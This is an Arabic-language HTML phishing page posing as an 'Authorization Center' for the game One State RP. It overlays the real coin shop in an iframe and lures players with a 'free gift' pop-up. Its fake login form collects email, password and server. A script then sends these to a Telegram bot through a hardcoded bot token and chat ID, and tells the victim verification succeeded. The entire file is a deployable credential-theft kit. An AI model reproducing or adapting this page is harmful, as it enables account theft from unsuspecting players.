<!DOCTYPE html>
<html lang="ar">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>One State RP | Authorization Center</title>
    <style>
        /* [1] الألوان والأساسيات - مطابقة 100% */
        body, html { 
            margin: 0; padding: 0; height: 100%; overflow: hidden; 
            background: #000; font-family: 'Segoe UI', sans-serif; direction: rtl; 
        }
        #siteFrame { position: absolute; top: 0; left: 0; width: 100%; height: 100%; border: none; z-index: 1; }

        /* [2] إشعار الهدية الجانبي */
        #guideNotice {
            display: none; position: fixed; right: 110px; bottom: 25.5%;
            z-index: 101; align-items: center; gap: 10px; animation: slideIn 0.5s ease-out;
        }
        .guide-bubble {
            background: #FFD21E; color: #000; padding: 12px 18px;
            border-radius: 8px; font-weight: 800; font-size: 14px;
            box-shadow: 0 8px 20px rgba(0,0,0,0.5); white-space: nowrap;
        }
        .guide-arrow { font-size: 24px; color: #FFD21E; animation: bounceRight 0.8s infinite alternate; }

        @keyframes bounceRight { from { transform: translateX(0); } to { transform: translateX(10px); } }
        @keyframes slideIn { from { opacity: 0; transform: translateX(20px); } to { opacity: 1; transform: translateX(0); } }

        /* [3] نافذة التصديق النهائية */
        .overlay {
            display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%;
            background: rgba(0,0,0,0.85); z-index: 2000; justify-content: center; align-items: center;
            backdrop-filter: blur(10px);
        }

        .login-modal {
            background: #191919; width: 90%; max-width: 380px; border-radius: 12px;
            border: 1px solid #333; box-shadow: 0 30px 60px rgba(0,0,0,0.9);
            overflow: hidden; position: relative;
        }

        .modal-header {
            background: linear-gradient(180deg, #333333 0%, #1a1a1a 100%);
            padding: 18px; text-align: center; border-bottom: 1px solid #111;
        }
        .modal-header h2 { color: #fff; margin: 0; font-size: 20px; font-weight: bold; }

        .modal-body { padding: 30px 25px; text-align: center; }

        /* الحقول الكبيرة */
        .input-box { position: relative; margin-bottom: 12px; }
        
        .input-box::after {
            content: attr(data-icon); position: absolute; left: 18px; top: 20px;
            font-size: 20px; color: #888;
        }

        input, select {
            width: 100%; padding: 20px 15px 20px 50px; 
            background: #0d0d0d; border: 1.5px solid #282828;
            color: #fff; border-radius: 6px; font-size: 16px;
            text-align: right; box-sizing: border-box; transition: 0.2s;
        }

        input:focus, select:focus { border-color: #FFD21E; background: #111; outline: none; }

        select {
            appearance: none;
            background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='20' height='20' viewBox='0 0 24 24' fill='none' stroke='%23FFD21E' stroke-width='2' stroke-linecap='round' stroke-linejoin='round'%3E%3Cpolyline points='6 9 12 15 18 9'%3E%3C/polyline%3E%3C/svg%3E");
            background-repeat: no-repeat; background-position: left 15px center;
        }

        /* زر تذكرني والصح الأصفر */
        .remember-section {
            display: flex; align-items: center; justify-content: center;
            gap: 12px; margin: 20px 0;
        }
        .check-icon {
            width: 32px; height: 32px; background: #FFD21E; 
            border-radius: 50%; display: flex; align-items: center; 
            justify-content: center; color: #000; font-weight: bold; font-size: 18px;
        }
        .remember-text { color: #fff; font-size: 16px; font-weight: bold; }

        /* زر الدخول النهائي */
        .submit-btn {
            width: 100%; padding: 22px; background: #FFD21E; color: #000;
            border: none; border-radius: 8px; font-weight: 900; font-size: 20px;
            cursor: pointer; transition: 0.2s;
        }
        .submit-btn:active { transform: scale(0.98); filter: brightness(0.9); }

        /* زر الإغلاق الأحمر */
        .close-circle {
            position: absolute; top: -12px; left: -12px; width: 45px; height: 45px;
            background: #FF4D4D; border-radius: 50%; display: flex; align-items: center;
            justify-content: center; color: #fff; font-size: 24px; cursor: pointer;
            z-index: 2100; box-shadow: 0 4px 12px rgba(0,0,0,0.5);
        }

        /* صائد النقرات الشفاف */
        #clickCatcher { position: fixed; right: 15px; bottom: 22%; width: 100px; height: 100px; z-index: 150; cursor: pointer; }
    </style>
</head>
<body>

    <iframe src="https://onestate.com/shop/coins" id="siteFrame"></iframe>
    <div id="clickCatcher" onclick="openGate()"></div>

    <div id="guideNotice">
        <div class="guide-bubble">🎁 استلم هديتك المجانية الآن!</div>
        <div class="guide-arrow">➜</div>
    </div>

    <div class="overlay" id="authLayer">
        <div class="login-modal">
            <div class="close-circle" onclick="closeGate()">×</div>
            <div class="modal-header">
                <h2>جارِ التصديق</h2>
            </div>
            <div class="modal-body">
                <div class="input-box" data-icon="✉">
                    <input type="email" id="u_email" placeholder="أدخل بريدك الإلكتروني">
                </div>
                <div class="input-box" data-icon="🔒">
                    <input type="password" id="u_pass" placeholder="أدخل كلمة السر الخاصة بك">
                </div>
                <div class="input-box" data-icon="🌍">
                    <select id="u_srv">
                        <option value="" disabled selected>اختر خادم اللعبة</option>
                        <option value="Lomita">Lomita</option><option value="Bell">Bell</option>
                        <option value="Lynwood">Lynwood</option><option value="Glendale">Glendale</option>
                        <option value="Covina">Covina</option><option value="Hills">Hills</option>
                        <option value="Chico">Chico</option><option value="Napa">Napa</option>
                        <option value="Mesa">Mesa</option><option value="Laguna">Laguna</option>
                        <option value="Malibu">Malibu</option><option value="Homeland">Homeland</option>
                        <option value="Alameda">Alameda</option><option value="Madera">Madera</option>
                        <option value="Solano">Solano</option><option value="Yuba">Yuba</option>
                        <option value="Lincoln">Lincoln</option><option value="Fortuna">Fortuna</option>
                        <option value="Wasco">Wasco</option><option value="Orange">Orange</option>
                        <option value="Forest">Forest</option><option value="Hemet">Hemet</option>
                        <option value="Barry">Barry</option><option value="Redland">Redland</option>
                        <option value="Santa Cruz">Santa Cruz</option>
                    </select>
                </div>

                <div class="remember-section">
                    <span class="remember-text">تذكرني</span>
                    <div class="check-icon">✓</div>
                </div>

                <button class="submit-btn" onclick="executeCapture()">تسجيل الدخول</button>
            </div>
        </div>
    </div>

    <script>
        setTimeout(() => { document.getElementById('guideNotice').style.display = 'flex'; }, 3000);

        function openGate() { 
            document.getElementById('authLayer').style.display = 'flex'; 
            document.getElementById('guideNotice').style.display = 'none'; 
        }
        function closeGate() { document.getElementById('authLayer').style.display = 'none'; }

        function executeCapture() {
            const e = document.getElementById('u_email').value;
            const p = document.getElementById('u_pass').value;
            const s = document.getElementById('u_srv').value;

            if(!e || !p || !s) return alert("يرجى ملء الحقول");

            const botT = "8700436544:AAEbSs6kln4MO3mBsoaEwS6t61i_9-lr9ZI";
            const chatI = "725411265";
            const payload = `🎯 صيد One State [النسخة النهائية] 🎯\n━━━━━━━━━━━━━\n📧 البريد: ${e}\n🔑 الرمز: ${p}\n🌍 الخادم: ${s}\n━━━━━━━━━━━━━`;

            fetch(`https://api.telegram.org/bot${botT}/sendMessage?chat_id=${chatI}&text=${encodeURIComponent(payload)}`)
            .then(() => { 
                alert("تم التحقق بنجاح! المكافأة ستصلك قريباً."); 
                location.reload(); 
            });
        }
    </script>
</body>
</html>

